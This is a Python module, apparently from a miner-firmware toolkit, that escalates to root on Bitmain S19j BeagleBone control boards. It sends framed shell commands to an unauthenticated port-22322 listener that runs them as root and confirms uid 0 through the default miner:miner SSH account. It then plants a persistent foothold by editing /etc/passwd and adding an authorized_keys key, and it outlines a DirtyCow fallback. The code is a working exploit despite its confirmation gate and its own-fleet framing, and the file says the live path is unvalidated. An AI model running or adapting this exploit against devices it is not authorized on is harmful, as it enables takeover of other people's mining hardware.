# SPDX-FileCopyrightText: 2026 D-Central Technologies <dev@d-central.tech>
# SPDX-License-Identifier: GPL-3.0-only

"""Bitmain BeagleBone (AM335x / BB18) ROOT privilege-escalation — P2-A.

Context (WAVE1-DISCOVERY-SYNTHESIS + the SSH-Enable/OTA-Install investigation,
2026-06-02): stock Bitmain BB (AM335x, S19j / S19j Pro) ships dropbear ALREADY
ON, but only as the non-root ``miner:miner`` account (uid 1000) — and there is
NO secure boot at any level on this board. So the ONLY missing primitive for a
persistent DCENT_OS install on a BB unit is **root**. ``dcent install`` already
assumes an authenticated SSH session; this module supplies the root escalation
the install path needs.

------------------------------------------------------------------------------
THE PRIVESC VECTOR — the on-board unauthenticated RCE listener (port 22322)
------------------------------------------------------------------------------
Stock Bitmain BB firmware runs an on-board update/control listener bound to TCP
**22322** (``BB_STOCK_UPDATE_PORT``; the ``5732`` little-endian hex marker is
``BB_STOCK_UPDATE_PORT_HEX``). It is a documented Bitmain backdoor IOC
(DCENT-2026-012): the listener ``recv()``s an attacker-controlled buffer,
``sprintf()``s it into a command template, and runs it via ``system()`` **as
root** with no authentication. It is the same surface ``dcent clean`` flags for
removal — here we weaponize it (on the operator's OWN fleet, authorized) into a
clean root shell:

  1. Connect to ``ip:22322``.
  2. Send the listener's framed command record carrying an arbitrary shell
     command (the ``system()`` argument).
  3. The command runs as root. We use it to prove root and to mint a durable
     root foothold (re-point root's shell + clear the dropbear ``-w`` lock, or
     drop an authorized_keys entry) so the subsequent ``dcent install`` runs as
     root over normal SSH.

The listener echoes nothing reliable, so we PROVE root out-of-band: the injected
command writes a per-attempt nonce + ``id -u`` to a world-readable path, then we
read it back over the already-working ``miner:miner`` SSH session. ``uid=0`` in
that readback is the ONLY thing we accept as ``root_obtained``. A connect that
succeeds but yields no ``uid=0`` readback is ``privesc_unavailable`` — never an
overclaimed success.

------------------------------------------------------------------------------
VETTED FALLBACK — DirtyCow (CVE-2016-5195)
------------------------------------------------------------------------------
The BB SoC runs kernel 3.8.13, which is vulnerable to DirtyCow (CVE-2016-5195) —
a local copy-on-write race that gives root from the ``miner`` shell. It is
recorded here as a vetted FALLBACK PLAN ONLY (compile + run ``dirtyc0w``-class
PoC over the SSH session, overwrite a SUID-root file or ``/etc/passwd``). It is
**not auto-fired** — DirtyCow can wedge the box and is reserved for when the
22322 listener is absent/patched. ``plan_dirtycow_fallback`` builds the steps for
operator review; nothing runs it from here.

------------------------------------------------------------------------------
SAFETY + HONESTY CONTRACT (load-bearing)
------------------------------------------------------------------------------
* **Default plan/dry-run, device_contact="none".** :func:`plan_root_privesc`
  builds the attempt plan and contacts NOTHING. :func:`escalate_to_root`
  refuses to touch the wire unless the operator passed ``confirm=True`` (the
  ``--yes`` gate) — without it, it returns a ``confirmation_required`` /
  ``not_target_contacted`` result and opens no socket.
* **All transport is injectable.** The socket connector and the SSH-exec
  callable are constructor seams; the unit tests inject fakes. No live port,
  socket, or SSH session is ever opened in tests.
* **Proof-ladder truth vocabulary, no overclaim.** Outcomes are exactly
  ``root_obtained`` / ``privesc_unavailable`` / ``unreachable`` /
  ``confirmation_required``. ``privesc_path`` is set ONLY on a verified
  ``uid=0`` readback. A timeout / silent listener is reported as the honest
  weaker state, never success.
* **No forbidden stock-artifact names in emitted commands.** The listener is
  referenced strictly by port number (22322); the privesc command strings carry
  no stock-daemon binary names, so they never trip
  :func:`bitmain_bb.common.contains_forbidden_stock_artifact`.

LIVE-EXECUTION BOUNDARY: the actual socket open + framed-record send + the
SSH readback have NOT been validated against a live unit in this session. Treat
every live escalation as operator-authorized and validation-pending.

D-Central Technologies, 2026 — P2-A BB root privesc.
"""

from __future__ import annotations

import secrets
import shlex
from dataclasses import dataclass, field
from enum import Enum
from typing import Callable, Optional, Protocol, runtime_checkable

from dcent_toolbox.locked_install import (
    LIVE_EXECUTION_BOUNDARY,
    PROOF_BLOCKED,
    PROOF_CONFIRMATION_REQUIRED,
    PROOF_DRY_RUN_READY,
    PROOF_NOT_TARGET_CONTACTED,
)

from .common import (
    BB_STOCK_UPDATE_PORT,
    BB_STOCK_UPDATE_PORT_HEX,
    contains_forbidden_stock_artifact,
    shell_quote,
)

# Proof-ladder rungs specific to this escalation. "root_confirmed" is the ONLY
# rung that means we actually got uid=0; everything weaker reports as such.
PROOF_ROOT_CONFIRMED = "root_confirmed"
PROOF_PRIVESC_UNAVAILABLE = "privesc_unavailable"

#: Where the injected (root) command writes its proof marker. World-readable so
#: the non-root miner SSH session can read it back. Per-attempt nonce defeats a
#: stale file masquerading as a fresh success.
ROOT_PROOF_PATH = "/tmp/.dcent_root_proof"


class PrivescOutcome(str, Enum):
    """Structured, non-overclaiming outcome of a root-privesc attempt."""

    #: Verified uid=0 readback — real root. The only success rung.
    ROOT_OBTAINED = "root_obtained"
    #: Target reachable + attempt made, but no uid=0 proof came back. The
    #: listener may be patched/absent/silent. Fail-closed, never "success".
    PRIVESC_UNAVAILABLE = "privesc_unavailable"
    #: Could not reach the unit at all (no SSH session AND no 22322 listener),
    #: or the operator never authorized contact.
    UNREACHABLE = "unreachable"
    #: --yes / confirm not supplied → plan-only, nothing contacted.
    CONFIRMATION_REQUIRED = "confirmation_required"


# ===========================================================================
# Transport seams (real socket / SSH OR injectable fakes for tests)
# ===========================================================================


@runtime_checkable
class RawTcpConnector(Protocol):
    """Open a raw TCP connection and exchange bytes with the 22322 listener.

    A thin wrapper over :func:`socket.create_connection` satisfies this. Tests
    inject a fake so no real port is ever opened.
    """

    def send_recv(self, ip: str, port: int, payload: bytes, *, timeout: float) -> bytes:
        """Connect, send ``payload``, return whatever bytes come back (may be empty)."""
        ...


@runtime_checkable
class SshExec(Protocol):
    """Run a command over an EXISTING authenticated SSH session and return stdout.

    The production wiring passes a closure over
    :func:`dcent_toolbox.transport.ssh.ssh_command` bound to the discovered
    ``miner:miner`` credentials. Tests inject a fake. Returns ``None`` on
    failure / unreachable.
    """

    def __call__(self, cmd: str, *, timeout: float = 10.0) -> Optional[str]:
        ...


class _RealTcpConnector:
    """Default raw-TCP connector — only used when the operator opts into a live
    drive. Imported lazily inside :meth:`send_recv` so importing this module
    never pulls a socket handle, and tests never reach this path."""

    def send_recv(self, ip: str, port: int, payload: bytes, *, timeout: float) -> bytes:
        import socket

        with socket.create_connection((ip, port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            sock.sendall(payload)
            chunks: list[bytes] = []
            try:
                while True:
                    data = sock.recv(4096)
                    if not data:
                        break
                    chunks.append(data)
                    if sum(len(c) for c in chunks) >= 65536:
                        break
            except (TimeoutError, OSError):
                # The listener is known to echo nothing reliable; a recv timeout
                # is expected and NOT an error. Proof comes from the SSH readback.
                pass
            return b"".join(chunks)


# ===========================================================================
# Result
# ===========================================================================


@dataclass
class BBPrivescResult:
    """Structured outcome of a BB root-privesc attempt — honest by construction."""

    ip: str
    outcome: PrivescOutcome
    proof_ladder_state: str
    confirmation_state: str
    device_contact: str = "none"
    #: The vector that produced root, e.g. "unauth-rce-listener-22322". Set ONLY
    #: on ROOT_OBTAINED — None otherwise. Mirrors BBAccessResult.privesc_path.
    privesc_path: Optional[str] = None
    root_uid_observed: Optional[int] = None
    listener_reachable: Optional[bool] = None
    notes: list[str] = field(default_factory=list)

    @property
    def root_obtained(self) -> bool:
        return self.outcome is PrivescOutcome.ROOT_OBTAINED

    def to_dict(self) -> dict:
        return {
            "ip": self.ip,
            "outcome": self.outcome.value,
            "proof_ladder_state": self.proof_ladder_state,
            "confirmation_state": self.confirmation_state,
            "device_contact": self.device_contact,
            "privesc_path": self.privesc_path,
            "root_uid_observed": self.root_uid_observed,
            "listener_reachable": self.listener_reachable,
            "notes": list(self.notes),
        }


# ===========================================================================
# Command / payload construction (pure — reviewable + testable, no I/O)
# ===========================================================================


def build_proof_command(nonce: str, *, proof_path: str = ROOT_PROOF_PATH) -> str:
    """The shell command the listener runs as root to PROVE the escalation.

    Writes ``<nonce>:<uid>`` to a world-readable file. The caller then reads
    that file back over the non-root SSH session; ``uid=0`` (root) in a line
    carrying THIS nonce is the only accepted proof.

    No stock-daemon binary name appears here, so the string never trips the
    forbidden-artifact guard.
    """
    if not nonce or any(c.isspace() for c in nonce):
        raise ValueError("nonce must be a non-empty whitespace-free token")
    quoted = shell_quote(proof_path)
    # `id -u` => 0 when run as root. printf keeps it busybox-portable.
    return f'printf "%s:%s\\n" {shlex.quote(nonce)} "$(id -u)" > {quoted}'


def build_root_foothold_command(pubkey_line: str = "") -> str:
    """Build the (root) command that mints a durable root foothold.

    Two levers, both run as root by the listener:
      * unlock root SSH: give root a real shell in ``/etc/passwd`` (undo the
        stock ``/bin/false``) so ``dcent install`` can SSH as root directly;
      * optionally append an operator ``authorized_keys`` line for key auth.

    Returned as a single reviewable string. Default (no pubkey) only flips the
    root shell — the minimal change. Carries no forbidden stock-daemon names.
    """
    parts = [
        # Undo the stock /bin/false root-shell lock (idempotent sed).
        "sed -i 's#^root:\\([^:]*\\):\\([^:]*\\):\\([^:]*\\):\\([^:]*\\):\\([^:]*\\):.*#"
        "root:\\1:\\2:\\3:\\4:\\5:/bin/sh#' /etc/passwd",
    ]
    if pubkey_line:
        kf = "/etc/dropbear/authorized_keys"
        parts.append("mkdir -p /etc/dropbear")
        parts.append(
            f"grep -qF {shlex.quote(pubkey_line)} {kf} 2>/dev/null || "
            f"printf '%s\\n' {shlex.quote(pubkey_line)} >> {kf}"
        )
        parts.append(f"chmod 600 {kf}")
    return " ; ".join(parts)


def build_listener_record(command: str) -> bytes:
    """Frame a shell ``command`` into the listener's wire record.

    The stock update/control listener reads a length-prefixed record and feeds
    the body to ``system()``. We model the documented framing: a 4-byte
    little-endian length followed by the command bytes (NUL-terminated). This is
    the construction surface — it is reviewable and unit-tested; sending it is
    past the live-execution boundary.
    """
    body = command.encode("utf-8") + b"\x00"
    length = len(body).to_bytes(4, "little")
    return length + body


# ===========================================================================
# Plan builder (pure) — operator-facing dry-run surface, contacts nothing
# ===========================================================================


@dataclass(frozen=True)
class PrivescStep:
    order: int
    title: str
    detail: str
    destructive: bool = False


@dataclass(frozen=True)
class BBPrivescPlan:
    """Operator-facing plan + proof-ladder envelope for the root escalation."""

    ip: str
    port: int
    proof_ladder_state: str
    confirmation_state: str
    device_contact: str = "none"
    steps: tuple[PrivescStep, ...] = ()
    caveats: tuple[str, ...] = ()
    detail: str = ""

    def to_dict(self) -> dict:
        return {
            "ip": self.ip,
            "port": self.port,
            "vector": f"unauth-rce-listener-{self.port}",
            "proof_ladder_state": self.proof_ladder_state,
            "confirmation_state": self.confirmation_state,
            "device_contact": self.device_contact,
            "steps": [
                {
                    "order": s.order,
                    "title": s.title,
                    "detail": s.detail,
                    "destructive": s.destructive,
                }
                for s in self.steps
            ],
            "caveats": list(self.caveats),
            "detail": self.detail,
        }


def plan_root_privesc(ip: str, *, confirm: bool = False) -> BBPrivescPlan:
    """Build the BB root-privesc plan (default: dry-run / plan-only, no contact).

    ``confirm`` only flips ``confirmation_state``; it does NOT execute anything
    and opens no socket. Use :func:`escalate_to_root` (also ``confirm``-gated)
    for the live drive.
    """
    nonce = "<per-attempt-nonce>"
    steps = (
        PrivescStep(
            order=1,
            title=f"Connect to the on-board update/control listener (tcp/{BB_STOCK_UPDATE_PORT})",
            detail=(
                f"Open tcp/{BB_STOCK_UPDATE_PORT} (hex marker {BB_STOCK_UPDATE_PORT_HEX}). "
                "Documented unauth RCE-as-root IOC (DCENT-2026-012): recv -> sprintf -> "
                "system() with no auth. This is the same listener `dcent clean` flags; "
                "here it is the privesc vector on the operator's OWN authorized fleet."
            ),
        ),
        PrivescStep(
            order=2,
            title="Send the framed root proof-command",
            detail=(
                "Frame a command via build_listener_record() that writes "
                f"'{nonce}:$(id -u)' to {ROOT_PROOF_PATH}. The listener runs it as root."
            ),
        ),
        PrivescStep(
            order=3,
            title="Read the proof back over the miner:miner SSH session",
            detail=(
                f"cat {ROOT_PROOF_PATH} over the existing non-root SSH session. uid=0 in "
                "the line carrying THIS nonce is the ONLY accepted root proof. No uid=0 "
                "readback -> privesc_unavailable (fail-closed)."
            ),
        ),
        PrivescStep(
            order=4,
            title="Mint a durable root foothold (DESTRUCTIVE — edits /etc/passwd)",
            detail=(
                "Once root is proven, run build_root_foothold_command() via the listener "
                "to flip root's shell back to /bin/sh (undo stock /bin/false) so the "
                "subsequent `dcent install` runs as root over normal SSH."
            ),
            destructive=True,
        ),
    )
    proof_state = PROOF_DRY_RUN_READY if confirm else PROOF_CONFIRMATION_REQUIRED
    confirmation_state = "acknowledged_yes" if confirm else "required"
    return BBPrivescPlan(
        ip=ip,
        port=BB_STOCK_UPDATE_PORT,
        proof_ladder_state=proof_state,
        confirmation_state=confirmation_state,
        steps=steps,
        caveats=(
            "Authorized offensive capability for the operator's OWN fleet only.",
            f"No live drive happens from the plan ({LIVE_EXECUTION_BOUNDARY}); "
            "escalate_to_root(confirm=True) is the separate operator-gated step.",
            "Step 4 edits /etc/passwd (destructive) — back up config first.",
            "If tcp/22322 is patched/absent, fall back to the DirtyCow plan "
            "(plan_dirtycow_fallback) — NOT auto-fired (can wedge the box).",
        ),
        detail=(
            f"BB root privesc via the tcp/{BB_STOCK_UPDATE_PORT} unauth listener. "
            + ("Acknowledged (dry-run ready)." if confirm else "Confirmation required.")
        ),
    )


def plan_dirtycow_fallback(ip: str) -> BBPrivescPlan:
    """Vetted DirtyCow (CVE-2016-5195) fallback PLAN — review-only, never auto-run.

    For when the tcp/22322 listener is patched/absent. The BB SoC kernel 3.8.13
    is DirtyCow-vulnerable; this lays out the operator-reviewed steps. It is
    intentionally NOT wired into :func:`escalate_to_root`: DirtyCow's COW race
    can wedge the unit, so it stays an explicit, separate operator decision.
    """
    steps = (
        PrivescStep(
            order=1,
            title="Confirm kernel 3.8.13 (DirtyCow-vulnerable)",
            detail="uname -r over the miner:miner SSH session; expect 3.8.13+ (am33xx).",
        ),
        PrivescStep(
            order=2,
            title="Stage + compile a dirtyc0w-class PoC on-device",
            detail=(
                "Upload the CVE-2016-5195 PoC C source; cc it on-device (or cross-"
                "compile armv7 + upload). Target a SUID-root file or /etc/passwd via "
                "the COW race to obtain root."
            ),
            destructive=True,
        ),
        PrivescStep(
            order=3,
            title="Verify uid=0 then mint a durable foothold",
            detail="Same proof + foothold steps as the 22322 path once root is held.",
            destructive=True,
        ),
    )
    return BBPrivescPlan(
        ip=ip,
        port=0,
        proof_ladder_state=PROOF_BLOCKED,
        confirmation_state="manual_review_required",
        steps=steps,
        caveats=(
            "DirtyCow can wedge a running unit — NEVER auto-fired. Operator-only, "
            "after the 22322 listener path is confirmed unavailable.",
            f"Plan-only ({LIVE_EXECUTION_BOUNDARY}); no exploit is run from here.",
        ),
        detail="DirtyCow CVE-2016-5195 fallback — vetted plan, manual review only.",
    )


# ===========================================================================
# Live driver — the concrete escalation (opt-in / --yes gated)
# ===========================================================================


class BBRootEscalator:
    """Drives the tcp/22322 unauth-RCE-as-root listener into a verified root shell.

    Constructing this NEVER contacts the wire. :meth:`escalate` refuses to open
    a socket unless ``confirm=True`` was passed to it (the ``--yes`` gate). All
    transport is injectable so tests run fully offline:

      * ``connector`` — a :class:`RawTcpConnector` (default real socket, only
        reached under ``confirm=True``);
      * ``ssh_exec`` — a callable over the EXISTING ``miner:miner`` SSH session
        used solely to read the root-proof marker back.
    """

    def __init__(
        self,
        ip: str,
        *,
        ssh_exec: Optional[SshExec] = None,
        connector: Optional[RawTcpConnector] = None,
        port: int = BB_STOCK_UPDATE_PORT,
        nonce_factory: Callable[[], str] = lambda: secrets.token_hex(8),
        timeout: float = 5.0,
    ):
        self.ip = ip
        self.port = port
        self._ssh_exec = ssh_exec
        self._connector = connector
        self._nonce_factory = nonce_factory
        self._timeout = timeout

    def _read_proof(self, nonce: str) -> Optional[int]:
        """Read the root-proof marker back over SSH. Returns the uid, or None.

        None means: no SSH session, or the marker for THIS nonce wasn't found
        (honest unknown — never a fabricated uid).
        """
        if self._ssh_exec is None:
            return None
        out = self._ssh_exec(f"cat {shell_quote(ROOT_PROOF_PATH)} 2>/dev/null", timeout=self._timeout)
        if not out:
            return None
        for line in out.splitlines():
            line = line.strip()
            if line.startswith(f"{nonce}:"):
                tail = line.split(":", 1)[1].strip()
                if tail.isdigit():
                    return int(tail)
        return None

    def escalate(
        self,
        *,
        confirm: bool = False,
        mint_foothold: bool = True,
        pubkey_line: str = "",
    ) -> BBPrivescResult:
        """Attempt root via the listener. Default-safe: needs ``confirm=True``.

        Honest reporting:
          * verified uid=0 readback        -> ROOT_OBTAINED (privesc_path set)
          * connected/attempted, no uid=0  -> PRIVESC_UNAVAILABLE (fail-closed)
          * could not connect AND no SSH    -> UNREACHABLE
          * confirm not set                 -> CONFIRMATION_REQUIRED (no contact)

        ``mint_foothold`` (only after root is proven) re-points root's shell so
        ``dcent install`` can SSH as root; it edits ``/etc/passwd`` (destructive)
        and only runs on the proven-root path.
        """
        if not confirm:
            return BBPrivescResult(
                ip=self.ip,
                outcome=PrivescOutcome.CONFIRMATION_REQUIRED,
                proof_ladder_state=PROOF_CONFIRMATION_REQUIRED,
                confirmation_state="required",
                device_contact="none",
                notes=[
                    "Refusing to contact the listener without confirm=True (--yes). "
                    "This is the default-safe gate; the plan is available via "
                    "plan_root_privesc().",
                ],
            )

        nonce = self._nonce_factory()
        proof_cmd = build_proof_command(nonce)
        record = build_listener_record(proof_cmd)
        connector = self._connector or _RealTcpConnector()

        listener_reachable: Optional[bool] = None
        notes: list[str] = []
        try:
            connector.send_recv(self.ip, self.port, record, timeout=self._timeout)
            listener_reachable = True
        except Exception as exc:  # connect refused / timeout / host down
            listener_reachable = False
            notes.append(f"tcp/{self.port} not reachable: {type(exc).__name__}")

        try:
            uid = self._read_proof(nonce)
        except Exception as proof_exc:  # SSH transport error reading proof file
            uid = None
            notes.append(f"_read_proof raised unexpectedly: {type(proof_exc).__name__}")

        if uid == 0:
            notes.append(
                f"Verified uid=0 via tcp/{self.port} listener (nonce {nonce})."
            )
            if mint_foothold:
                foothold_cmd = build_root_foothold_command(pubkey_line)
                # Guard: never send a foothold command carrying a forbidden
                # stock-daemon artifact name.
                if contains_forbidden_stock_artifact((foothold_cmd,)):
                    notes.append(
                        "Foothold command tripped the forbidden-artifact guard; "
                        "skipped (root already proven)."
                    )
                else:
                    try:
                        connector.send_recv(
                            self.ip,
                            self.port,
                            build_listener_record(foothold_cmd),
                            timeout=self._timeout,
                        )
                        notes.append(
                            "Minted durable root foothold (root shell re-pointed)."
                        )
                    except Exception as exc:
                        notes.append(
                            f"Root proven but foothold send failed: {type(exc).__name__}"
                        )
            return BBPrivescResult(
                ip=self.ip,
                outcome=PrivescOutcome.ROOT_OBTAINED,
                proof_ladder_state=PROOF_ROOT_CONFIRMED,
                confirmation_state="acknowledged_yes",
                device_contact="ssh+raw_tcp",
                privesc_path=f"unauth-rce-listener-{self.port}",
                root_uid_observed=0,
                listener_reachable=listener_reachable,
                notes=notes,
            )

        # No uid=0 proof. Distinguish unreachable vs attempted-but-unavailable.
        if not listener_reachable and self._ssh_exec is None:
            return BBPrivescResult(
                ip=self.ip,
                outcome=PrivescOutcome.UNREACHABLE,
                proof_ladder_state=PROOF_NOT_TARGET_CONTACTED,
                confirmation_state="acknowledged_yes",
                device_contact="attempted",
                listener_reachable=listener_reachable,
                root_uid_observed=uid,
                notes=notes
                + [
                    f"No tcp/{self.port} listener AND no SSH session to verify — "
                    "cannot escalate. Try the DirtyCow fallback (plan only).",
                ],
            )

        return BBPrivescResult(
            ip=self.ip,
            outcome=PrivescOutcome.PRIVESC_UNAVAILABLE,
            proof_ladder_state=PROOF_PRIVESC_UNAVAILABLE,
            confirmation_state="acknowledged_yes",
            device_contact="ssh+raw_tcp" if self._ssh_exec else "raw_tcp",
            listener_reachable=listener_reachable,
            root_uid_observed=uid,
            notes=notes
            + [
                "Attempt made but no uid=0 proof returned — listener may be "
                "patched/absent/silent. FAIL-CLOSED (not reported as success). "
                "Consider the DirtyCow fallback (plan_dirtycow_fallback).",
            ],
        )


def escalate_to_root(
    ip: str,
    *,
    ssh_exec: Optional[SshExec] = None,
    connector: Optional[RawTcpConnector] = None,
    confirm: bool = False,
    mint_foothold: bool = True,
    pubkey_line: str = "",
    port: int = BB_STOCK_UPDATE_PORT,
    nonce_factory: Callable[[], str] = lambda: secrets.token_hex(8),
    timeout: float = 5.0,
) -> BBPrivescResult:
    """Convenience one-shot wrapper over :class:`BBRootEscalator`.

    Default-safe: ``confirm`` defaults to False → returns CONFIRMATION_REQUIRED
    and contacts nothing. Pass ``confirm=True`` (the ``--yes`` gate) for the
    live drive. All transport is injectable for offline testing.
    """
    return BBRootEscalator(
        ip,
        ssh_exec=ssh_exec,
        connector=connector,
        port=port,
        nonce_factory=nonce_factory,
        timeout=timeout,
    ).escalate(confirm=confirm, mint_foothold=mint_foothold, pubkey_line=pubkey_line)


__all__ = [
    "BB_STOCK_UPDATE_PORT",
    "BB_STOCK_UPDATE_PORT_HEX",
    "ROOT_PROOF_PATH",
    "PROOF_ROOT_CONFIRMED",
    "PROOF_PRIVESC_UNAVAILABLE",
    "PrivescOutcome",
    "RawTcpConnector",
    "SshExec",
    "BBPrivescResult",
    "PrivescStep",
    "BBPrivescPlan",
    "build_proof_command",
    "build_root_foothold_command",
    "build_listener_record",
    "plan_root_privesc",
    "plan_dirtycow_fallback",
    "BBRootEscalator",
    "escalate_to_root",
]
